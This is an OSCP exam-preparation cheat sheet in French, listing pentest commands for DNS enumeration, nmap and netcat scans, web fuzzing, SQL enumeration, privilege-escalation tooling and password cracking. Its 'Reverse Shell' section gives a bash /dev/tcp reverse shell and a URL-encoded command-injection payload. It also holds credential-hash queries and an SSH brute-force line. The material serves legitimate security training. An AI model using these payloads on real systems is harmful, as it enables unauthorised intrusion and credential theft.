# 🛡️ OSCP Cheatlist & Notes – Commandes et Explications

Bienvenue sur la page dédiée à la collecte de commandes, outils et méthodologies OSCP.  
Retrouve ici des exemples concrets, des explications claires et des astuces pour chaque étape du pentest.

---

## 🖥️ Accès distant

**xfreerdp**  
Connexion à un serveur RDP (Windows Remote Desktop) :  
`xfreerdp /u:<username> /p:<password> /v:<ip_address>`

---

## 🕵️‍♂️ Information Gathering

### Enumération DNS

- **NS** : Serveur de noms (Name Server)
- **A** : Adresse IPv4
- **AAAA** : Adresse IPv6
- **MX** : Serveur de mail
- **PTR** : Recherche inversée (Reverse Lookup)
- **CNAME** : Alias (Canonical Name)
- **TXT** : Informations diverses (ex : SPF, DKIM)

### Commandes DNS

- **host**  
  `host www.example.com`  
  Affiche l'adresse IP associée à un domaine.

  `host -t MX example.com`  
  Affiche les serveurs mail du domaine.

- **dnsrecon**  
  `dnsrecon -d example.com -t std`  
  Enumération standard du domaine.

  `dnsrecon -d example.com -D ~/list.txt -t brt`  
  Brute force sur le DNS avec un wordlist.

- **dnsenum**  
  `dnsenum example.com`  
  Enumération avancée + tentative de transfert de zone.

---

## 🔗 Fonctionnement des protocoles

### TCP (Three-way handshake)

- SYN → SYN-ACK → ACK  
  Ouverture de connexion fiable.

### UDP

- Request → Response  
  Non fiable, pas de contrôle d’état.

---

## 🔍 Scan de ports

### Netcat

- **TCP**  
  `nc -nvv -w 1 -z <ip> <port-range>`  
  Ex : `nc -nvv -w 1 -z 192.168.1.10 20-80`

- **UDP**  
  `nc -nv -u -z -w 1 <ip> <port-range>`  
  Ex : `nc -nv -u -z -w 1 192.168.1.10 120-123`

### Nmap

- **Scan TCP furtif**  
  `nmap -sS <ip>`  
  (SYN scan, furtif)

- **Scan UDP**  
  `nmap -sU <ip>`

- **Scan combiné**  
  `sudo nmap -sU -sS <ip>`

- **Scan full port**  
  `nmap -sT -Pn -vvv -p- -sV <ip>`
  (Scan tous les ports, détection de version)

- **Export greppable**  
  `nmap <options> -oG <nomdefichier.txt>`

- **Scan top ports**  
  `nmap -sT -A --top-ports=20 <ip> -oG top-port-sweep.txt`

- **Détection OS et services**  
  `nmap -A <ip>`

- **Script vulnérabilité**  
  `sudo nmap -sV --script "vuln" <ip>`

- **Scan headers HTTP**  
  `nmap --script http-headers <ip>`

---

## 🕸️ Fuzzing & Enumération Web

- **wfuzz**  
  `wfuzz -u http://target/FUZZ -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt --hc 404`  
  (Fuzzing de répertoire, ignorer les 404)

- **Gobuster**  
  `gobuster dir -u http://target -w /usr/share/seclists/Discovery/Web-Content/common.txt`

- **Nikto**  
  `nikto -h http://target`  
  (Scan de vulnérabilités web)

- **Google Dorks**  
  Utiliser des requêtes avancées pour la recherche d’informations sensibles.

---

## 🐚 Reverse Shell

- **Payload Bash**  
  `bash -c "bash -i >& /dev/tcp/<IP>/<PORT> 0>&1"`

  Exemple à injecter :  
  `;bash -c "sh+-i+>%26+/dev/tcp/192.168.45.168/443+0>%261" %23`

---

## 🏦 SQL Injection & Enumération

- **MySQL**  
  `select system_user();`
  `select version ();`
  `show databases;`
  `SELECT user, authentication_string FROM mysql.user WHERE user = 'USERNAME';`

- **Impacket**  
  `impacket-mssqlclient Administrator:Lab123@iptarget -windows-auth`

- **SQL Server**  
  `SELECT @@version;`
  `SELECT name FROM sys.databases;`
  `SELECT * FROM namedatabase.information_schema.tables;`
  `select * from namedatabase.dbo.users;`

---

## 📄 Extraction de métadonnées

- **exiftool**  
  `exiftool -a -u brochure.pdf`  
  `-a` : affiche les balises dupliquées  
  `-u` : affiche les balises inconnues

---

## 🧩 Commandes Linux utiles

- **Recherche de fichiers**  
  `find / -name <nom_fichier> 2>/dev/null`
  (Recherche récursive, ignore les erreurs)

- **Affichage des ports ouverts**  
  `netstat -tuln`
  (Liste des ports TCP/UDP ouverts)

- **Affichage des connexions actives**  
  `ss -tulnp`
  (Plus moderne que netstat)

- **Liste des utilisateurs**  
  `cat /etc/passwd`

- **Affichage des groupes**  
  `cat /etc/group`

- **Affichage des droits sur un fichier**  
  `ls -l <fichier>`

- **Vérification des sudoers**  
  `cat /etc/sudoers`

---

## 🧑‍💻 Commandes Windows utiles

- **Liste des utilisateurs**  
  `net user`

- **Liste des groupes**  
  `net localgroup`

- **Liste des processus**  
  `tasklist`

- **Affichage des connexions réseau**  
  `netstat -ano`

- **Affichage des services**  
  `sc query`

- **Lister les partages**  
  `net share`

---

## 🔒 Enumération & Privesc

- **Linux – Enumération automatique**  
  `linpeas.sh`  
  `les.sh`  
  `unix-privesc-check`

- **Windows – Enumération automatique**  
  `winpeas.exe`  
  `Seatbelt.exe`  
  `SharpUp.exe`

- **Vérification des permissions SUID**  
  `find / -perm -4000 -type f 2>/dev/null`

- **Vérification des fichiers modifiables**  
  `find / -writable -type f 2>/dev/null`

---

## 📦 Outils complémentaires

- **Hydra**  
  `hydra -l <user> -P <wordlist> <ip> ssh`  
  (Brute force SSH)

- **John the Ripper**  
  `john --wordlist=<wordlist> --format=<format> <hashfile>`

- **CrackMapExec**  
  `cme smb <ip> -u <user> -p <pass> --shares`

- **BloodHound**  
  Analyse des relations AD (Active Directory)

---

## 📚 Astuces et ressources

- Toujours vérifier les résultats inattendus ou “bizarres”.
- Documenter chaque étape et chaque commande utilisée.
- Utiliser des wordlists à jour (SecLists).
- Penser à automatiser les tâches répétitives avec des scripts.

---

*Bonne préparation et bon pentest !*  
N’hésite pas à enrichir cette page avec tes propres trouvailles et techniques.